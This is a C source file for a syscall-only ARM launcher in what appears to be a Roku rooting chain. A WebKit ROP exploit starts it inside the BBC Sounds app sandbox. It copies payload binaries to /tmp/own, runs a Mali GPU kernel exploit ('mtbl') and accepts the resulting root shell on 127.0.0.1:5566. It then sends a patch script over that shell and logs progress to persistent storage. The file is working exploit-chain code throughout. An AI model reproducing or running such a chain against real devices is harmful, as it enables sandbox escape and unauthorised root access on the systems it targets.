/* PC-free reroot launcher for the gated BBC Sounds package.
 *
 * The webkit ROP in poc.html execs this from /pkg:/lib/launcher (inside the
 * app sandbox, uid 501).  It replaces the PC-side drop/root_patch chain:
 *   - copies the payload files from /pkg:/lib to /tmp/own (exec tmpfs)
 *   - listens on 127.0.0.1:5566 and runs the Mali exploit (mtbl, patched to
 *     call back to 127.0.0.1:5566)
 *   - accepts the root shell (rshell7 spawned by mtbl) and runs
 *     /tmp/own/busybox sh /tmp/own/patchonly.sh over it (patch6 + setup.sh +
 *     store reinstall, all on device)
 * No PC, no DNS, no network.  Logs: /tmp/own/launcher.log + root.log
 * (patchonly.sh copies them to /nvram/appstore/run/).
 *
 * Built freestanding (raw syscalls, no libc):
 *   clang --target=arm-linux-gnueabi -march=armv7-a -O2 -fno-builtin \
 *         -ffreestanding -fno-stack-protector -nostdlib -static \
 *         -fuse-ld=lld -Wl,-e,_start -o launcher.elf launcher.c
 */
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;
typedef long l;

static inline l sc(l n, l a, l b, l c, l d, l e, l f) {
    register l r0 __asm__("r0") = a;
    register l r1 __asm__("r1") = b;
    register l r2 __asm__("r2") = c;
    register l r3 __asm__("r3") = d;
    register l r4 __asm__("r4") = e;
    register l r5 __asm__("r5") = f;
    register l r7 __asm__("r7") = n;
    __asm__ volatile ("svc 0" : "+r"(r0)
                      : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7)
                      : "memory");
    return r0;
}

#define SYS_exit    1
#define SYS_read    3
#define SYS_write   4
#define SYS_open    5
#define SYS_close   6
#define SYS_execve  11
#define SYS_chmod   15
#define SYS_rename  38
#define SYS_mkdir   39
#define SYS_dup2    63
#define SYS_poll    168
#define SYS_socket  281
#define SYS_bind    282
#define SYS_listen  284
#define SYS_accept  285
#define SYS_fork    2
#define SYS_setsockopt 294

#define O_RDONLY 0
#define O_WRONLY 1
#define O_CREAT  0100
#define O_TRUNC  01000
#define O_APPEND 02000
#define O_WR   (O_WRONLY | O_CREAT | O_TRUNC)

struct pollfd { int fd; short events; short revents; };
struct sockaddr_in { u16 family; u16 port; u32 addr; u8 zero[8]; };

static int logfd = -1;

static u32 slen(const char *s) { u32 n = 0; while (s[n]) n++; return n; }
static void wr(int fd, const char *s) { if (fd >= 0) sc(SYS_write, fd, (l)s, slen(s), 0, 0, 0); }
static void log_s(const char *s) { wr(logfd, s); }
static void log_hex(l v) {
    static const char hx[] = "0123456789abcdef";
    char b[11];
    b[0] = '0'; b[1] = 'x';
    for (int i = 0; i < 8; i++) b[2 + i] = hx[(v >> (28 - 4 * i)) & 15];
    b[10] = 0;
    log_s(b);
}

/* Persistent chain progress marker: appends one line to
 * /persist:/chain.step in the plugin's persistent ext2 mount so a run that
 * ends in a watchdog reset still leaves its last step behind. */
static void mark(const char *s) {
    l fd = sc(SYS_open, (l)"/persist:/chain.step",
              O_WRONLY | O_CREAT | O_APPEND, 0644, 0, 0, 0);
    if (fd < 0) return;
    sc(SYS_write, fd, (l)s, slen(s), 0, 0, 0);
    sc(SYS_write, fd, (l)"\n", 1, 0, 0, 0);
    sc(SYS_close, fd, 0, 0, 0, 0, 0);
}

/* Start a fresh chain.step for this run, keeping the previous run's markers
 * as chain.prev.step (so the persist image does not fill up over time). */
static void mark_new(const char *s) {
    sc(SYS_rename, (l)"/persist:/chain.step", (l)"/persist:/chain.prev.step",
       0, 0, 0, 0);
    l fd = sc(SYS_open, (l)"/persist:/chain.step",
              O_WRONLY | O_CREAT | O_TRUNC, 0644, 0, 0, 0);
    if (fd < 0) return;
    sc(SYS_write, fd, (l)s, slen(s), 0, 0, 0);
    sc(SYS_write, fd, (l)"\n", 1, 0, 0, 0);
    sc(SYS_close, fd, 0, 0, 0, 0, 0);
}

static int copy_file(const char *src, const char *dst) {
    static char cbuf[32768];
    l in = sc(SYS_open, (l)src, O_RDONLY, 0, 0, 0, 0);
    if (in < 0) return -1;
    l out = sc(SYS_open, (l)dst, O_WR, 0755, 0, 0, 0);
    if (out < 0) { sc(SYS_close, in, 0, 0, 0, 0, 0); return -2; }
    for (;;) {
        l n = sc(SYS_read, in, (l)cbuf, sizeof(cbuf), 0, 0, 0);
        if (n <= 0) break;
        l off = 0;
        while (off < n) {
            l w = sc(SYS_write, out, (l)(cbuf + off), n - off, 0, 0, 0);
            if (w <= 0) { sc(SYS_close, in, 0, 0, 0, 0, 0); sc(SYS_close, out, 0, 0, 0, 0, 0); return -3; }
            off += w;
        }
    }
    sc(SYS_close, in, 0, 0, 0, 0, 0);
    sc(SYS_close, out, 0, 0, 0, 0, 0);
    sc(SYS_chmod, (l)dst, 0755, 0, 0, 0, 0);
    return 0;
}

/* Rolling receive buffer + forward-only scan so repeated waits see new text. */
static char rx[65536];
static int rxlen, gscan;

static int read_until(int fd, const char *needle, int nlen, int timeout_ms, int log2) {
    for (;;) {
        struct pollfd p;
        p.fd = fd; p.events = 1; p.revents = 0;
        l r = sc(SYS_poll, (l)&p, 1, timeout_ms, 0, 0, 0);
        if (r <= 0) return 0;                 /* timeout */
        char buf[1024];
        l n = sc(SYS_read, fd, (l)buf, sizeof(buf), 0, 0, 0);
        if (n <= 0) return -1;                /* EOF / error */
        if (log2 >= 0) sc(SYS_write, log2, (l)buf, n, 0, 0, 0);
        for (l i = 0; i < n && rxlen < (int)sizeof(rx); i++) rx[rxlen++] = buf[i];
        for (int i = gscan; i + nlen <= rxlen; i++) {
            int k = 0;
            while (k < nlen && rx[i + k] == needle[k]) k++;
            if (k == nlen) { gscan = i + nlen; return 1; }
        }
        if (gscan < rxlen - (nlen - 1)) gscan = rxlen - (nlen - 1);
        if (gscan < 0) gscan = 0;
    }
}

static void send_line(int fd, const char *s) {
    sc(SYS_write, fd, (l)s, slen(s), 0, 0, 0);
}

static int listen_local(void) {
    l s = sc(SYS_socket, 2, 1, 0, 0, 0, 0);     /* AF_INET, SOCK_STREAM */
    if (s < 0) return -1;
    int one = 1;
    sc(SYS_setsockopt, s, 2, 2, (l)&one, 4, 0); /* SO_REUSEADDR */
    struct sockaddr_in sa;
    sa.family = 2;
    sa.port = 0xbe15;                           /* htons(5566) */
    sa.addr = 0x0100007f;                       /* 127.0.0.1 */
    for (int i = 0; i < 8; i++) sa.zero[i] = 0;
    if (sc(SYS_bind, s, (l)&sa, 16, 0, 0, 0) < 0) { sc(SYS_close, s, 0, 0, 0, 0, 0); return -2; }
    if (sc(SYS_listen, s, 4, 0, 0, 0, 0) < 0) { sc(SYS_close, s, 0, 0, 0, 0, 0); return -3; }
    return (int)s;
}

int main(void) {
    sc(SYS_mkdir, (l)"/tmp/own", 0700, 0, 0, 0, 0);
    /* Re-exec from tmpfs.  Running from /pkg:/lib/launcher keeps a process
       mapped from the BBC Sounds plugin squashfs while Application closes the
       channel and unmounts it during the dev install, which can stall the
       teardown (time-bomb watchdog reset).  The old PC flow's drop ELF ran
       from /tmp/own; do the same.  Guard: only copy when /tmp/own/launcher
       does not exist yet (fresh boot /tmp/own is empty). */
    {
        l have = sc(SYS_open, (l)"/tmp/own/launcher", O_RDONLY, 0, 0, 0, 0);
        if (have < 0) {
            if (copy_file("/pkg:/lib/launcher", "/tmp/own/launcher.new") == 0) {
                sc(SYS_rename, (l)"/tmp/own/launcher.new",
                   (l)"/tmp/own/launcher", 0, 0, 0, 0);
                static char *av[2];
                av[0] = "launcher"; av[1] = 0;
                sc(SYS_execve, (l)"/tmp/own/launcher", (l)av, 0, 0, 0, 0);
            }
        } else {
            sc(SYS_close, have, 0, 0, 0, 0, 0);
        }
    }
    logfd = (int)sc(SYS_open, (l)"/tmp/own/launcher.log", O_WR, 0644, 0, 0, 0);
    log_s("launcher start\n");
    mark_new("launcher: start");

    static const char *names[] = { "busybox", "rshell", "mtbl", "patch6", "patchonly.sh" };
    static char src[64], dst[64];
    for (int i = 0; i < 5; i++) {
        const char *nm = names[i];
        const char *a = "/pkg:/lib/";
        const char *b = "/tmp/own/";
        int k = 0;
        while (a[k]) { src[k] = a[k]; k++; }
        for (int j = 0; nm[j]; j++) src[k++] = nm[j];
        src[k] = 0;
        k = 0;
        while (b[k]) { dst[k] = b[k]; k++; }
        for (int j = 0; nm[j]; j++) dst[k++] = nm[j];
        dst[k] = 0;
        int rc = copy_file(src, dst);
        if (rc != 0) {
            /* keep going if the file is already there (test harness) */
            l drc = sc(SYS_open, (l)dst, O_RDONLY, 0, 0, 0, 0);
            log_s("copy rc="); log_hex(rc); log_s(" dst="); log_hex(drc);
            log_s(" : "); log_s(nm); log_s("\n");
            if (drc < 0) return 2;
        } else {
            log_s("copied "); log_s(nm); log_s("\n");
        }
    }

    mark("launcher: copied");
    int ls = listen_local();
    if (ls < 0) { log_s("listen failed\n"); return 3; }
    log_s("listening on 127.0.0.1:5566\n");

    l pid = sc(SYS_fork, 0, 0, 0, 0, 0, 0);
    if (pid == 0) {
        sc(SYS_close, ls, 0, 0, 0, 0, 0);
        l mf = sc(SYS_open, (l)"/tmp/own/mtbl.log", O_WR, 0644, 0, 0, 0);
        if (mf >= 0) {
            sc(SYS_dup2, mf, 1, 0, 0, 0, 0);
            sc(SYS_dup2, mf, 2, 0, 0, 0, 0);
            if (mf > 2) sc(SYS_close, mf, 0, 0, 0, 0, 0);
        }
        char *av[2];
        av[0] = "mtbl"; av[1] = 0;
        /* Full PATH: the PC-driven chain inherits the app sandbox's
         * environment, but this launcher runs with envp=0.  Chain scripts use
         * chroot/setsid (in /usr/sbin and /usr/bin), which an empty/default
         * PATH can miss. */
        static char *ev[2];
        ev[0] = "PATH=/usr/sbin:/usr/bin:/bin:/sbin"; ev[1] = 0;
        sc(SYS_execve, (l)"/tmp/own/mtbl", (l)av, (l)ev, 0, 0, 0);
        sc(SYS_exit, 127, 0, 0, 0, 0, 0);
    }
    log_s("mtbl started\n");
    mark("launcher: mtbl started");

    struct pollfd ap;
    ap.fd = ls; ap.events = 1; ap.revents = 0;
    l pr = sc(SYS_poll, (l)&ap, 1, 40000, 0, 0, 0);
    if (pr <= 0) { log_s("accept timeout\n"); return 4; }
    l cfd = sc(SYS_accept, ls, 0, 0, 0, 0, 0);
    if (cfd < 0) { log_s("accept failed\n"); return 5; }
    log_s("root shell connected\n");
    mark("launcher: root shell connected");

    int rlog = (int)sc(SYS_open, (l)"/tmp/own/root.log", O_WR, 0644, 0, 0, 0);
    if (!read_until((int)cfd, "roku> ", 6, 15000, rlog)) {
        log_s("no prompt\n"); return 6;
    }
    log_s("prompt ok, running patchonly.sh\n");
    mark("launcher: patchonly sent");
    send_line((int)cfd, "/tmp/own/busybox sh /tmp/own/patchonly.sh 2>&1\n");

    /* setup.sh prints === RECON-DONE, then patchonly.sh prints it again.
     * The app may close mid-install (EOF) - the detached install helper in
     * real root finishes either way. */
    int r1 = read_until((int)cfd, "=== RECON-DONE", 14, 150000, rlog);
    if (r1 > 0) {
        log_s("setup done\n");
        mark("launcher: setup done");
        read_until((int)cfd, "=== RECON-DONE", 14, 15000, rlog);
    } else {
        log_s(r1 < 0 ? "socket closed\n" : "timeout waiting for setup\n");
        mark(r1 < 0 ? "launcher: socket closed" : "launcher: setup timeout");
    }
    log_s("launcher done\n");
    mark("launcher: exit");
    return 0;
}

void _start(void) {
    int r = main();
    sc(SYS_exit, r, 0, 0, 0, 0, 0);
    for (;;) {}
}
